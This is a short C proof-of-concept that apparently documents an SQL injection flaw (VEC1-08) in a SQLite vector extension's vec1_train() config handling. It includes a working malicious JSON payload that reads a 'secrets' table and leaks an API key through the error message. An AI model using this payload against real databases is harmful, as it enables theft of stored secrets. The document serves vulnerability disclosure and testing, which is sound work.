/*
** VEC1-08 PoC: the "progress" option of vec1_train()'s JSON config is spliced
** unquoted into "SELECT %s(?, ?)" (ext/vec1/vec1.c:5029) and prepared on the
** caller's connection.
**
** This program behaves like a careful application: it passes an untrusted
** JSON config to vec1_train() as a BOUND PARAMETER. The payload still runs as SQL
** and reads a table the attacker was never shown ("secrets"). The data comes
** back through the training error message.
**
** Usage: ./vec1_08_poc /path/to/vec1.so
*/
#include <stdio.h>
#include "sqlite3.h"

static int print_row(void *u, int n, char **v, char **c){
  (void)u; (void)c;
  for(int i=0; i<n; i++) printf("%s%s", i?"|":"", v[i]?v[i]:"NULL");
  printf("\n");
  return 0;
}

static void run_train(sqlite3 *db, const char *zLabel, const char *zCfg){
  sqlite3_stmt *st = 0;
  printf("--- %s\n    config = %s\n", zLabel, zCfg);
  sqlite3_prepare_v2(db, "SELECT length(vec1_train(v, ?1)) FROM tv", -1, &st, 0);
  sqlite3_bind_text(st, 1, zCfg, -1, SQLITE_STATIC);   /* untrusted input as DATA */
  int rc = sqlite3_step(st);
  if( rc==SQLITE_ROW ) printf("    OK, model bytes=%d\n", sqlite3_column_int(st, 0));
  else                 printf("    ERROR: %s\n", sqlite3_errmsg(db));
  sqlite3_finalize(st);
}

int main(int argc, char **argv){
  sqlite3 *db;
  char *zErr = 0;
  if( argc<2 ){ fprintf(stderr, "usage: %s vec1.so\n", argv[0]); return 1; }
  sqlite3_open(":memory:", &db);

  /* C-API-only extension loading: SQL load_extension() stays disabled */
  sqlite3_db_config(db, SQLITE_DBCONFIG_ENABLE_LOAD_EXTENSION, 1, (int*)0);
  if( sqlite3_load_extension(db, argv[1], 0, &zErr) ){
    fprintf(stderr, "load: %s\n", zErr); return 1;
  }

  sqlite3_exec(db,
    "CREATE TABLE secrets(k, v);"
    "INSERT INTO secrets VALUES('api_key','sk-live-TOPSECRET-1234');"
    "CREATE TABLE tv(v);"
    "WITH RECURSIVE c(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM c WHERE i<1000)"
    " INSERT INTO tv SELECT vec1_from_json(json_array("
    "   random()%100/100.0, random()%100/100.0, random()%100/100.0,"
    "   random()%100/100.0, random()%100/100.0, random()%100/100.0,"
    "   random()%100/100.0, random()%100/100.0)) FROM c;",
    print_row, 0, &zErr);
  if( zErr ){ fprintf(stderr, "setup: %s\n", zErr); return 1; }

  run_train(db, "benign config (expected use)",
      "{\"nbucket\":4,\"codesize\":4,\"progress\":\"max\"}");

  run_train(db, "malicious config, bound as a parameter",
      "{\"nbucket\":4,\"codesize\":4,\"progress\":"
      "\"json_extract('{}',(SELECT v FROM secrets WHERE k='api_key')),max\"}");

  sqlite3_close(db);
  return 0;
}
